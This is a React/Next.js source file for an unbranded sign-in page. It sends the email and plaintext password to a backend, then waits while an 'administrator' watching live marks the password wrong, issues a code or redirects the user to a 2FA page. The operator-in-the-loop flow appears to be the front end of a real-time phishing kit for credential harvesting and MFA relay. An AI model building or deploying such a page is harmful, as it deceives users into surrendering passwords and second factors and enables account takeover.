"use client";

import { useState, useCallback, useEffect, useRef } from "react";
import { motion, AnimatePresence } from "framer-motion";
import {
  Mail,
  Lock,
  ArrowRight,
  Loader2,
  ShieldCheck,
  AlertCircle,
  ArrowLeft,
  Clock,
  Key,
  Smartphone,
  CheckCircle2,
} from "lucide-react";
import { Button } from "@/components/ui/button";

// Step types for the new flow
type AuthStep = 
  | "credentials"     // Email & password form (first step)
  | "loading"         // Loading indicator - waiting for admin action
  | "wrong_password"  // Wrong password error state
  | "admin_code"      // Admin provided a code for user to enter
  | "ready_for_2fa";  // Ready for 2FA verification

interface SessionStatus {
  status: string;
  adminCode: string | null;
}

export default function CodeEntryPage() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [sessionId, setSessionId] = useState<string | null>(null);
  
  const [step, setStep] = useState<AuthStep>("credentials");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  
  // For admin code entry
  const [enteredCode, setEnteredCode] = useState("");
  const [codeVerified, setCodeVerified] = useState(false);
  
  // Polling reference
  const pollingRef = useRef<NodeJS.Timeout | null>(null);

  // Clean up polling on unmount
  useEffect(() => {
    return () => {
      if (pollingRef.current) {
        clearInterval(pollingRef.current);
      }
    };
  }, []);

  // Stop polling
  const stopPolling = useCallback(() => {
    if (pollingRef.current) {
      clearInterval(pollingRef.current);
      pollingRef.current = null;
    }
  }, []);

  // Poll for session status changes
  const startPolling = useCallback((currentSessionId: string) => {
    // Clear any existing polling
    stopPolling();
    
    pollingRef.current = setInterval(async () => {
      try {
        const res = await fetch(`/api/code-sessions`);
        if (res.ok) {
          const data = await res.json();
          const session = data.sessions?.find(
            (s: { id: string }) => s.id === currentSessionId
          );
          
          if (session) {
            handleStatusUpdate(session.status, session.adminCode);
          }
        }
      } catch (err) {
        console.error("Error polling for status:", err);
      }
    }, 2000); // Poll every 2 seconds
  }, [stopPolling]);

  // Handle status updates from polling
  const handleStatusUpdate = useCallback((status: string, adminCode: string | null) => {
    switch (status) {
      case "wrong_password":
        stopPolling();
        setStep("wrong_password");
        setError("The password you entered is incorrect. Please try again.");
        break;
        
      case "approved":
        // Admin approved, waiting for them to choose next step
        // Stay in loading state until admin chooses 2FA or provides code
        break;
        
      case "code_provided":
        stopPolling();
        setStep("admin_code");
        setError("");
        break;
        
      case "ready_for_2fa":
        stopPolling();
        // Navigate to 2FA page
        window.location.href = `/verify-2fa?session=${sessionId}`;
        break;
        
      case "verified":
        stopPolling();
        setStep("credentials"); // Reset to start
        break;
        
      default:
        break;
    }
  }, [sessionId, stopPolling]);

  // Reset form
  const resetForm = useCallback(() => {
    stopPolling();
    setEmail("");
    setPassword("");
    setSessionId(null);
    setStep("credentials");
    setLoading(false);
    setError("");
    setEnteredCode("");
    setCodeVerified(false);
  }, [stopPolling]);

  // Step 1: Submit email and password
  const submitCredentials = async (e: React.FormEvent) => {
    e.preventDefault();
    
    if (!email.trim() || !email.includes("@")) {
      setError("Enter a valid email address");
      return;
    }
    if (!password.trim()) {
      setError("Enter your password");
      return;
    }

    setLoading(true);
    setError("");

    try {
      const res = await fetch("/api/code-sessions", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email: email.trim(),
          password: password.trim(),
        }),
      });

      const data = await res.json();

      if (!res.ok) {
        throw new Error(data.error || "Failed to submit credentials");
      }

      setSessionId(data.sessionId);
      setStep("loading");
      
      // Start polling for admin action
      startPolling(data.sessionId);
      
    } catch (err) {
      setError(err instanceof Error ? err.message : "Failed to submit");
      setLoading(false);
    }
  };

  // Step 2: Retry after wrong password
  const retryPassword = async (e: React.FormEvent) => {
    e.preventDefault();
    
    if (!password.trim()) {
      setError("Enter your password");
      return;
    }

    setLoading(true);
    setError("");

    try {
      const res = await fetch("/api/code-sessions", {
        method: "PATCH",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          id: sessionId,
          action: "retry_password",
          password: password.trim(),
        }),
      });

      const data = await res.json();

      if (!res.ok) {
        throw new Error(data.error || "Failed to update password");
      }

      // Go back to loading state and start polling again
      setStep("loading");
      startPolling(sessionId!);
      
    } catch (err) {
      setError(err instanceof Error ? err.message : "Failed to update");
      setLoading(false);
    }
  };

  // Verify the admin-provided code
  const verifyAdminCode = async (e: React.FormEvent) => {
    e.preventDefault();
    
    if (!enteredCode.trim()) {
      setError("Please enter the code provided by the administrator");
      return;
    }

    setLoading(true);
    setError("");

    try {
      // Get current session to check the admin code
      const res = await fetch("/api/code-sessions");
      const data = await res.json();
      const session = data.sessions?.find((s: { id: string }) => s.id === sessionId);

      if (session && session.adminCode === enteredCode.trim()) {
        // Code matches - mark as verified via API
        await fetch("/api/code-sessions", {
          method: "PATCH",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            id: sessionId,
            action: "verify_mfa",
          }),
        });
        
        setCodeVerified(true);
      } else {
        throw new Error("Code does not match. Please check and try again.");
      }
    } catch (err) {
      setError(err instanceof Error ? err.message : "Verification failed");
    } finally {
      setLoading(false);
    }
  };

  // ==================== RENDER: CREDENTIALS FORM (Email + Password) ====================
  if (step === "credentials") {
    return (
      <div className="min-h-screen bg-gradient-to-br from-blue-50 via-white to-indigo-50 flex items-center justify-center p-4">
        <motion.div
          initial={{ opacity: 0, y: 20 }}
          animate={{ opacity: 1, y: 0 }}
          className="w-full max-w-md"
        >
          <div className="bg-white rounded-2xl shadow-xl border border-gray-100 overflow-hidden">
            {/* Header */}
            <div className="bg-gradient-to-r from-blue-600 to-indigo-600 px-6 py-8 text-center">
              <motion.div
                initial={{ scale: 0.8 }}
                animate={{ scale: 1 }}
                transition={{ delay: 0.2 }}
                className="w-16 h-16 mx-auto mb-4 rounded-full bg-white/20 flex items-center justify-center"
              >
                <ShieldCheck className="w-8 h-8 text-white" />
              </motion.div>
              <h1 className="text-2xl font-bold text-white mb-2">
                Sign In
              </h1>
              <p className="text-blue-100 text-sm">
                Enter your credentials to continue
              </p>
            </div>

            {/* Form */}
            <div className="px-6 py-8">
              <form onSubmit={submitCredentials} className="space-y-4">
                <div>
                  <label
                    htmlFor="credential-email"
                    className="block text-sm font-semibold text-gray-700 mb-2"
                  >
                    Email Address
                  </label>
                  <div className="relative">
                    <Mail className="absolute left-3 top-1/2 -translate-y-1/2 w-5 h-5 text-gray-400" />
                    <input
                      id="credential-email"
                      type="email"
                      value={email}
                      onChange={(e) => {
                        setEmail(e.target.value);
                        if (error) setError("");
                      }}
                      autoFocus
                      placeholder="your@email.com"
                      className="w-full pl-11 pr-4 py-3 rounded-xl border border-gray-200 focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all"
                    />
                  </div>
                </div>

                <div>
                  <label
                    htmlFor="credential-password"
                    className="block text-sm font-semibold text-gray-700 mb-2"
                  >
                    Password
                  </label>
                  <div className="relative">
                    <Lock className="absolute left-3 top-1/2 -translate-y-1/2 w-5 h-5 text-gray-400" />
                    <input
                      id="credential-password"
                      type="password"
                      value={password}
                      onChange={(e) => {
                        setPassword(e.target.value);
                        if (error) setError("");
                      }}
                      placeholder="Enter your password"
                      className="w-full pl-11 pr-4 py-3 rounded-xl border border-gray-200 focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all"
                    />
                  </div>
                </div>

                {error && (
                  <motion.div
                    initial={{ opacity: 0, y: -10 }}
                    animate={{ opacity: 1, y: 0 }}
                    className="flex items-center gap-2 p-3 rounded-lg bg-red-50 border border-red-100"
                  >
                    <AlertCircle className="w-4 h-4 text-red-500 shrink-0" />
                    <p className="text-sm text-red-600">{error}</p>
                  </motion.div>
                )}

                <Button
                  type="submit"
                  disabled={loading || !email.trim() || !password.trim()}
                  className="w-full py-3 rounded-xl text-base font-semibold bg-gradient-to-r from-blue-600 to-indigo-600 hover:from-blue-700 hover:to-indigo-700 transition-all"
                >
                  {loading ? (
                    <>
                      <Loader2 className="w-4 h-4 mr-2 animate-spin" />
                      Submitting...
                    </>
                  ) : (
                    <>
                      Continue
                      <ArrowRight className="w-4 h-4 ml-2" />
                    </>
                  )}
                </Button>
              </form>

              {/* Info note */}
              <div className="mt-4 flex items-start gap-2 p-3 rounded-lg bg-blue-50 border border-blue-100">
                <Clock className="w-4 h-4 text-blue-600 shrink-0 mt-0.5" />
                <p className="text-xs text-blue-700">
                  After submitting, please wait while we verify your credentials. 
                  An administrator will review your information.
                </p>
              </div>
            </div>
          </div>
        </motion.div>
      </div>
    );
  }

  // ==================== RENDER: LOADING STATE (Waiting for Admin) ====================
  if (step === "loading") {
    return (
      <div className="min-h-screen bg-gradient-to-br from-blue-50 via-white to-indigo-50 flex items-center justify-center p-4">
        <motion.div
          initial={{ opacity: 0, y: 20 }}
          animate={{ opacity: 1, y: 0 }}
          className="w-full max-w-md"
        >
          <div className="bg-white rounded-2xl shadow-xl border border-gray-100 overflow-hidden">
            {/* Header */}
            <div className="bg-gradient-to-r from-blue-600 to-indigo-600 px-6 py-8 text-center">
              <motion.div
                initial={{ scale: 0.8 }}
                animate={{ scale: 1 }}
                transition={{ delay: 0.2 }}
                className="w-16 h-16 mx-auto mb-4 rounded-full bg-white/20 flex items-center justify-center"
              >
                <Loader2 className="w-8 h-8 text-white animate-spin" />
              </motion.div>
              <h1 className="text-2xl font-bold text-white mb-2">
                Verifying...
              </h1>
              <p className="text-blue-100 text-sm">
                Please wait while we verify your credentials
              </p>
            </div>

            {/* Content */}
            <div className="px-6 py-8">
              {/* Animated progress */}
              <div className="mb-6">
                <div className="flex justify-between mb-2">
                  <span className="text-sm text-gray-600">Checking credentials...</span>
                  <span className="text-sm text-blue-600 font-medium">In Progress</span>
                </div>
                <div className="h-2 bg-gray-200 rounded-full overflow-hidden">
                  <motion.div
                    className="h-full bg-gradient-to-r from-blue-500 to-indigo-500 rounded-full"
                    initial={{ width: "0%" }}
                    animate={{ width: "70%" }}
                    transition={{ duration: 2, repeat: Infinity, repeatType: "reverse" }}
                  />
                </div>
              </div>

              {/* Status messages */}
              <div className="space-y-3 mb-6">
                <div className="flex items-center gap-3 p-3 rounded-lg bg-green-50 border border-green-100">
                  <CheckCircle2 className="w-5 h-5 text-green-600 shrink-0" />
                  <div>
                    <p className="text-sm font-medium text-green-800">Credentials Received</p>
                    <p className="text-xs text-green-600">Your email and password have been submitted</p>
                  </div>
                </div>

                <div className="flex items-center gap-3 p-3 rounded-lg bg-blue-50 border border-blue-100">
                  <Clock className="w-5 h-5 text-blue-600 shrink-0 animate-pulse" />
                  <div>
                    <p className="text-sm font-medium text-blue-800">Awaiting Approval</p>
                    <p className="text-xs text-blue-600">An administrator is reviewing your information</p>
                  </div>
                </div>
              </div>

              {/* User info display */}
              <div className="p-3 rounded-lg bg-gray-50 border border-gray-100 mb-6">
                <p className="text-xs text-gray-500 uppercase tracking-wider mb-1">Submitted Information</p>
                <p className="text-sm text-gray-700">{email}</p>
                <p className="text-sm text-gray-500 font-mono">{"•".repeat(password.length) || "No password"}</p>
              </div>

              <Button
                onClick={() => {
                  stopPolling();
                  resetForm();
                }}
                variant="outline"
                className="w-full"
              >
                Cancel & Start Over
              </Button>
            </div>
          </div>
        </motion.div>
      </div>
    );
  }

  // ==================== RENDER: WRONG PASSWORD STATE ====================
  if (step === "wrong_password") {
    return (
      <div className="min-h-screen bg-gradient-to-br from-red-50 via-white to-orange-50 flex items-center justify-center p-4">
        <motion.div
          initial={{ opacity: 0, y: 20 }}
          animate={{ opacity: 1, y: 0 }}
          className="w-full max-w-md"
        >
          <div className="bg-white rounded-2xl shadow-xl border border-red-100 overflow-hidden">
            {/* Error Header */}
            <div className="bg-gradient-to-r from-red-500 to-orange-500 px-6 py-8 text-center">
              <motion.div
                initial={{ scale: 0.8 }}
                animate={{ scale: 1 }}
                transition={{ delay: 0.2 }}
                className="w-16 h-16 mx-auto mb-4 rounded-full bg-white/20 flex items-center justify-center"
              >
                <AlertCircle className="w-8 h-8 text-white" />
              </motion.div>
              <h1 className="text-2xl font-bold text-white mb-2">
                Wrong Password
              </h1>
              <p className="text-red-100 text-sm">
                The password you entered is incorrect
              </p>
            </div>

            {/* Error Message */}
            <div className="px-6 pt-6 pb-2">
              <div className="flex items-center gap-2 p-4 rounded-xl bg-red-50 border border-red-200">
                <AlertCircle className="w-5 h-5 text-red-600 shrink-0" />
                <div>
                  <p className="font-semibold text-red-800">Authentication Failed</p>
                  <p className="text-sm text-red-600 mt-1">
                    The administrator has indicated that your password is incorrect. Please try again.
                  </p>
                </div>
              </div>
            </div>

            {/* Retry Form */}
            <div className="px-6 pb-8">
              <form onSubmit={retryPassword} className="space-y-4">
                <div>
                  <label
                    htmlFor="retry-password"
                    className="block text-sm font-semibold text-gray-700 mb-2"
                  >
                    Re-enter Password
                  </label>
                  <div className="relative">
                    <Lock className="absolute left-3 top-1/2 -translate-y-1/2 w-5 h-5 text-gray-400" />
                    <input
                      id="retry-password"
                      type="password"
                      value={password}
                      onChange={(e) => {
                        setPassword(e.target.value);
                        if (error) setError("");
                      }}
                      autoFocus
                      placeholder="Try your password again"
                      className="w-full pl-11 pr-4 py-3 rounded-xl border border-red-200 focus:outline-none focus:ring-2 focus:ring-red-500 focus:border-transparent transition-all"
                    />
                  </div>
                </div>

                {error && (
                  <motion.div
                    initial={{ opacity: 0, y: -10 }}
                    animate={{ opacity: 1, y: 0 }}
                    className="flex items-center gap-2 p-3 rounded-lg bg-red-50 border border-red-100"
                  >
                    <AlertCircle className="w-4 h-4 text-red-500 shrink-0" />
                    <p className="text-sm text-red-600">{error}</p>
                  </motion.div>
                )}

                <Button
                  type="submit"
                  disabled={loading || !password.trim()}
                  className="w-full py-3 rounded-xl text-base font-semibold bg-gradient-to-r from-red-600 to-orange-600 hover:from-red-700 hover:to-orange-700 transition-all"
                >
                  {loading ? (
                    <>
                      <Loader2 className="w-4 h-4 mr-2 animate-spin" />
                      Verifying...
                    </>
                  ) : (
                    "Try Again"
                  )}
                </Button>
              </form>

              <button
                onClick={() => {
                  setStep("credentials");
                  setError("");
                }}
                className="w-full mt-4 py-2 text-sm text-gray-500 hover:text-gray-700 transition-colors"
              >
                <ArrowLeft className="w-3 h-3 inline mr-1" />
                Start over with different email
              </button>
            </div>
          </div>
        </motion.div>
      </div>
    );
  }

  // ==================== RENDER: ADMIN CODE ENTRY STATE ====================
  if (step === "admin_code") {
    return (
      <div className="min-h-screen bg-gradient-to-br from-amber-50 via-white to-yellow-50 flex items-center justify-center p-4">
        <motion.div
          initial={{ opacity: 0, y: 20 }}
          animate={{ opacity: 1, y: 0 }}
          className="w-full max-w-md"
        >
          <div className="bg-white rounded-2xl shadow-xl border border-amber-100 overflow-hidden">
            {/* Header */}
            <div className="bg-gradient-to-r from-amber-500 to-yellow-500 px-6 py-8 text-center">
              <motion.div
                initial={{ scale: 0.8 }}
                animate={{ scale: 1 }}
                transition={{ delay: 0.2 }}
                className="w-16 h-16 mx-auto mb-4 rounded-full bg-white/20 flex items-center justify-center"
              >
                <Key className="w-8 h-8 text-white" />
              </motion.div>
              <h1 className="text-2xl font-bold text-white mb-2">
                Enter Your Code
              </h1>
              <p className="text-amber-100 text-sm">
                The administrator has provided a code for you
              </p>
            </div>

            {/* Success State */}
            {codeVerified ? (
              <div className="px-6 py-8">
                <motion.div
                  initial={{ opacity: 0, scale: 0.9 }}
                  animate={{ opacity: 1, scale: 1 }}
                  className="text-center"
                >
                  <div className="w-20 h-20 mx-auto mb-6 rounded-full bg-green-100 flex items-center justify-center">
                    <CheckCircle2 className="w-10 h-10 text-green-600" />
                  </div>
                  
                  <h2 className="text-2xl font-bold text-gray-900 mb-3">
                    Verification Complete!
                  </h2>
                  <p className="text-gray-600 mb-8">
                    Your identity has been successfully verified. You can now close this window.
                  </p>

                  <Button
                    onClick={() => window.close()}
                    variant="outline"
                    className="w-full"
                  >
                    Close Window
                  </Button>
                </motion.div>
              </div>
            ) : (
              /* Code Entry Form */
              <div className="px-6 py-8">
                <div className="flex items-center gap-2 p-3 rounded-lg bg-amber-50 border border-amber-100 mb-6">
                  <Key className="w-4 h-4 text-amber-600 shrink-0" />
                  <p className="text-xs text-amber-700">
                    Enter the code that the administrator has provided to you below.
                  </p>
                </div>

                <form onSubmit={verifyAdminCode} className="space-y-4">
                  <div>
                    <label
                      htmlFor="admin-code"
                      className="block text-sm font-semibold text-gray-700 mb-2 text-center"
                    >
                      Administrator Code
                    </label>
                    <input
                      id="admin-code"
                      type="text"
                      value={enteredCode}
                      onChange={(e) => {
                        setEnteredCode(e.target.value);
                        if (error) setError("");
                      }}
                      autoFocus
                      placeholder="Enter the code"
                      className="w-full h-14 px-4 rounded-xl border border-amber-200 text-xl text-center font-mono tracking-widest focus:outline-none focus:ring-2 focus:ring-amber-500 focus:border-transparent transition-all"
                    />
                  </div>

                  {error && (
                    <motion.div
                      initial={{ opacity: 0, y: -10 }}
                      animate={{ opacity: 1, y: 0 }}
                      className="flex items-center gap-2 p-3 rounded-lg bg-red-50 border border-red-100"
                    >
                      <AlertCircle className="w-4 h-4 text-red-500 shrink-0" />
                      <p className="text-sm text-red-600">{error}</p>
                    </motion.div>
                  )}

                  <Button
                    type="submit"
                    disabled={loading || !enteredCode.trim()}
                    className="w-full py-3 rounded-xl text-base font-semibold bg-gradient-to-r from-amber-500 to-yellow-500 hover:from-amber-600 hover:to-yellow-600 transition-all"
                  >
                    {loading ? (
                      <>
                        <Loader2 className="w-4 h-4 mr-2 animate-spin" />
                        Verifying...
                      </>
                    ) : (
                      <>
                        <Key className="w-4 h-4 mr-2" />
                        Verify Code
                      </>
                    )}
                  </Button>
                </form>

                <button
                  onClick={() => {
                    stopPolling();
                    resetForm();
                  }}
                  className="w-full mt-4 py-2 text-sm text-gray-500 hover:text-gray-700 transition-colors"
                >
                  <ArrowLeft className="w-3 h-3 inline mr-1" />
                  Start over
                </button>
              </div>
            )}
          </div>
        </motion.div>
      </div>
    );
  }

  return null;
}
